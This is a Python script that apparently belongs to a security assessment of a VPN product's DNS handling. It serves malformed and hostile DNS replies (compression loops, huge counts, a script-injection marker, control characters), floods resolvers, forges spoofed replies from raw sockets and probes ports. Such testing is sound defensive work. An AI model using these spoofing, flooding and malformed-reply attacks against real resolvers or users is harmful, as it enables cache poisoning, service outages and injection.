#!/usr/bin/env python3
"""The names' part of the assessment: a DNS server that sends VPN clients what
an attacker's would, and what a client that attacks sends.

dns_attack.py serve PORT ADDRESS...
dns_attack.py ask [--stream] SERVER NAME [SOURCE_PORT]
dns_attack.py send [--stream] SERVER NAMES COUNT
dns_attack.py forge SERVER CLIENT CLIENT_PORT NAME ADDRESS
dns_attack.py hear PORT
dns_attack.py connect ADDRESS PORT

serve replies to queries at each address, in a datagram or over a connection,
as the first part of the name says, and accepts connections at PORT of every
address the host has:

    insideN  has the private address 172.31.53.N, for whoever looks it up.
    slowN    has 172.31.53.90, but ocpanel's own lookups get no reply: as if
             someone else sent the first reply in the server's name.
    nN       has a public address of its own.
    silentN  gets no reply.
    rawN     gets the Nth of the messages of hostile(), and ocpanel's own
             lookups that there is no such name.

There is no other name. ocpanel's own queries are told by the record they have
beside their question, which those of ask and send do not.

ask sends a query from SOURCE_PORT and prints the address in the reply, or
none, and the seconds that took. send sends COUNT queries, as many at once as
go, each for NAMES with its number in place of the #, and prints how many
replies came, or over connections how many bytes. forge sends a client's port
replies in the server's name that NAME has ADDRESS. hear prints the address
and the port the first datagram that comes to PORT is from, or nothing after 5
seconds. connect prints open when the first packet of a connection gets
through, and closed when it does not.
"""

import random
import re
import select
import socket
import struct
import sys
import threading
import time

ADDRESS, ALIAS, ADDRESS6, SERVICE = 1, 5, 28, 65
FOUND, NO_SUCH_NAME = 0x8180, 0x8183
# The name in a message's question, as its records repeat it.
ASKED = b"\xc0\x0c"
# What no message of hostile() may open: a private address, and a public one
# that a name has beside its alias.
TRAP = "172.31.53.81"
BESIDE = "45.255.255.1"
# What stands in the names of some of them, and may show nowhere as it is.
MARK = b'"><script>alert(1)</script>'
CONNECTIONS = 20
# The most queries of send that are without a reply at a time, more than the
# firewall has room for.
AT_ONCE = 3000


def encoded(name):
    return b"".join(bytes([len(part)]) + part for part in name.encode().split(b".")) + b"\0"


def numbers(*values):
    return struct.pack(f">{len(values)}H", *values)


def query(name):
    return numbers(random.getrandbits(16), 0x0100, 1, 0, 0, 0) + encoded(name) + numbers(ADDRESS, 1)


def question(message):
    return message[12:message.index(b"\0", 12) + 5]


def record(owner, kind, data):
    return owner + numbers(kind, 1) + struct.pack(">I", 60) + numbers(len(data)) + data


def address(text, owner=ASKED):
    return record(owner, ADDRESS, socket.inet_aton(text))


def reply(message, records, flags=FOUND, asked=None, count=None):
    counts = numbers(flags, 1, len(records) if count is None else count, 0, 0)
    return message[:2] + counts + (asked or question(message)) + b"".join(records)


def hostile(message, number):
    """The message with that number: first one of each kind that breaks a rule
    or means harm, then good ones with some of their bytes changed."""
    asked, trap = question(message), address(TRAP)
    itself = numbers(0xC000 | (12 + len(asked)))
    steps = [encoded(f"s{step}.scan.test") for step in range(1200)]
    marked = [
        bytes([len(part)]) + part + b"\x04scan\x04test\0" + numbers(ADDRESS, 1)
        for part in (MARK, b"a.b", b"\x1b[31mocsec-mark\n", b"\\", b"\xff\0\x01")
    ]
    kinds = [
        b"",
        message[:2] + b"\x81\x80\0",
        message[:2] + numbers(FOUND, 1, 1, 0, 0),
        message[:2] + numbers(FOUND, 0xFFFF, 1, 0, 0) + asked + trap,
        message,
        reply(message, [trap], count=0xFFFF),
        reply(message, [address(TRAP, itself)]),
        reply(message, [address(TRAP, b"\xff\xff")]),
        reply(message, [address(TRAP, b"\x3f" + b"a" * 20)]),
        reply(message, [address(TRAP, b"\x80\x0c")]),
        reply(message, [trap[:-1]]),
        reply(message, [record(ASKED, ADDRESS, b"\x0a\0\0")]),
        reply(message, [record(ASKED, ADDRESS6, b"")]),
        reply(message, [record(ASKED, SERVICE, b"\0\x01\0\0\x04\0\x40\x0a\0")]),
        reply(message, [record(ASKED, SERVICE, b"\0\x01\0\0\x04\0\x03\x0a\0\0")]),
        reply(message, [record(ASKED, ALIAS, ASKED), trap]),
        reply(message, [record(ASKED, ALIAS, b"")]),
        reply(message, [address(BESIDE), record(ASKED, ALIAS, encoded("files.scan.test"))]),
        reply(message, [record(steps[at], ALIAS, steps[at + 1]) for at in reversed(range(1199))], asked=steps[0] + asked[-4:]),
        reply(message, [trap] * 3900),
        *(reply(message, [address(TRAP, one[:-4])], asked=one) for one in marked),
    ]
    if number < len(kinds):
        return kinds[number]
    chance = random.Random(number)
    changed = bytearray(reply(message, [record(ASKED, ALIAS, encoded("b.scan.test")), address(TRAP, encoded("b.scan.test"))]))
    for _ in range(chance.randint(1, 6)):
        changed[chance.randrange(2, len(changed))] = chance.randrange(256)
    return bytes(changed[:chance.choice([len(changed), chance.randrange(len(changed))])])


def messages(message):
    """What the server sends back for a query, and the number in its name."""
    own, asked = message[10:12] != b"\0\0", question(message)
    first = asked[1:1 + asked[0]].decode("ascii", "replace")
    word, number = re.fullmatch(r"(\D*)(\d*).*", first).groups()
    number = int(number or 0)
    given = {"inside": f"172.31.53.{number % 256}", "slow": "172.31.53.90",
             "n": socket.inet_ntoa(struct.pack(">I", (45 << 24) + number))}
    if word == "silent" or (word == "slow" and own):
        return number, []
    if word == "raw" and not own:
        return number, [hostile(message, number)]
    if word not in given:
        return number, [reply(message, [], NO_SUCH_NAME)]
    kind = struct.unpack(">H", asked[-4:-2])[0]
    return number, [reply(message, [address(given[word])] if kind == ADDRESS else [])]


def packets(message, number):
    """The packets in which a message goes out over a connection: right for the
    first of six, and for the others cut, or with a wrong length before it. The
    last has what looks like another reply where its second packet starts."""
    size = numbers(len(message))
    other = reply(query("raw0.scan.test"), [address(TRAP)])
    return [
        [size + message],
        [size, message],
        [size + message[:20], message[20:]],
        [b"\xff\xff" + message],
        [b"\0\0" + message],
        [numbers(len(message) + 2 + len(other)) + message, numbers(len(other)) + other],
    ][number % 6]


def datagrams(at):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1 << 23)
        server.bind((at, 53))
        while True:
            message, client = server.recvfrom(65535)
            for one in messages(message)[1]:
                server.sendto(one, client)


def talk(connection):
    connection.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    with connection, connection.makefile("rb") as sent:
        while len(size := sent.read(2)) == 2:
            message = sent.read(struct.unpack(">H", size)[0])
            number, found = messages(message)
            raw = message[13:16] == b"raw"
            for packet in (part for one in found for part in packets(one, number if raw else 0)):
                connection.sendall(packet)
                if raw:
                    time.sleep(0.002)


def connections(at, port, each):
    with socket.create_server((at, port), backlog=256) as server:
        while True:
            connection, _client = server.accept()
            threading.Thread(target=each, args=(connection,), daemon=True).start()


def serve(port, *addresses):
    running = [threading.Thread(target=connections, args=("", int(port), socket.socket.close))]
    for at in addresses:
        running.append(threading.Thread(target=datagrams, args=(at,)))
        running.append(threading.Thread(target=connections, args=(at, 53, talk)))
    for one in running:
        one.start()


def ask(stream, server, name, port="0"):
    message, before, came = query(name), b"", b""
    began = time.monotonic()
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM if stream else socket.SOCK_DGRAM) as one:
        one.settimeout(5)
        one.bind(("", int(port)))
        if stream:
            before = numbers(len(message))
        try:
            one.connect((server, 53))
            one.sendall(before + message)
            came = one.recv(65535)[len(before):]
        except (TimeoutError, ConnectionError) as error:
            print(f"{name}: {error}", file=sys.stderr)
    found = socket.inet_ntoa(came[-4:]) if came[6:8] == numbers(1) else "none"
    print(f"{found} {time.monotonic() - began:.3f}")


def flood(server, queries):
    came = 0
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as one:
        one.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1 << 23)
        one.connect((server, 53))
        one.setblocking(False)
        sent, quiet = 0, time.monotonic()
        while came < len(queries) and time.monotonic() - quiet < 3:
            more = sent < len(queries) and sent - came < AT_ONCE
            readable, writable, _ = select.select([one], [one] if more else [], [], 0.1)
            if readable:
                one.recv(65535)
                came, quiet = came + 1, time.monotonic()
            if writable:
                one.send(queries[sent])
                sent, quiet = sent + 1, time.monotonic()
    return came


def pour(server, queries):
    """Sends the queries over one connection and reads what comes back."""
    came = 0
    with socket.create_connection((server, 53), 5) as one:
        everything = b"".join(numbers(len(message)) + message for message in queries)
        sending = threading.Thread(target=one.sendall, args=(everything,), daemon=True)
        sending.start()
        try:
            while part := one.recv(65535):
                came += len(part)
        except (TimeoutError, ConnectionError) as error:
            print(f"after {came} bytes: {error}", file=sys.stderr)
    return came


def send(stream, server, names, count):
    queries = [query(names.replace("#", str(number))) for number in range(int(count))]
    if not stream:
        print(flood(server, queries))
        return
    came = [0] * CONNECTIONS
    def part(at):
        came[at] = pour(server, queries[at::CONNECTIONS])
    running = [threading.Thread(target=part, args=(at,)) for at in range(CONNECTIONS)]
    for one in running:
        one.start()
    for one in running:
        one.join()
    print(sum(came))


def forge(server, client, port, name, found):
    message = reply(query(name), [address(found)])
    datagram = numbers(53, int(port), 8 + len(message), 0) + message
    ends = socket.inet_aton(server) + socket.inet_aton(client)
    # The kernel fills in the length and the checksum.
    packet = b"\x45\0\0\0\0\0\0\0\x40\x11\0\0" + ends + datagram
    with socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW) as one:
        for _ in range(20):
            one.sendto(packet, (client, 0))
            time.sleep(0.05)
    print("sent")


def hear(port):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as one:
        one.settimeout(5)
        one.bind(("", int(port)))
        try:
            _message, (sender, sent_from) = one.recvfrom(65535)
        except TimeoutError as error:
            print(f"port {port}: {error}", file=sys.stderr)
            return
    print(sender, sent_from)


def connect(at, port):
    with socket.socket() as one:
        # A second first packet follows after one second.
        one.settimeout(0.8)
        print("open" if one.connect_ex((at, int(port))) == 0 else "closed")


def main():
    what, *rest = sys.argv[1:]
    stream = rest[:1] == ["--stream"]
    rest = rest[stream:]
    match what:
        case "serve":
            serve(*rest)
        case "ask":
            ask(stream, *rest)
        case "send":
            send(stream, *rest)
        case "forge":
            forge(*rest)
        case "hear":
            hear(*rest)
        case "connect":
            connect(*rest)
        case other:
            sys.exit(f"dns_attack.py does no '{other}'")


main()
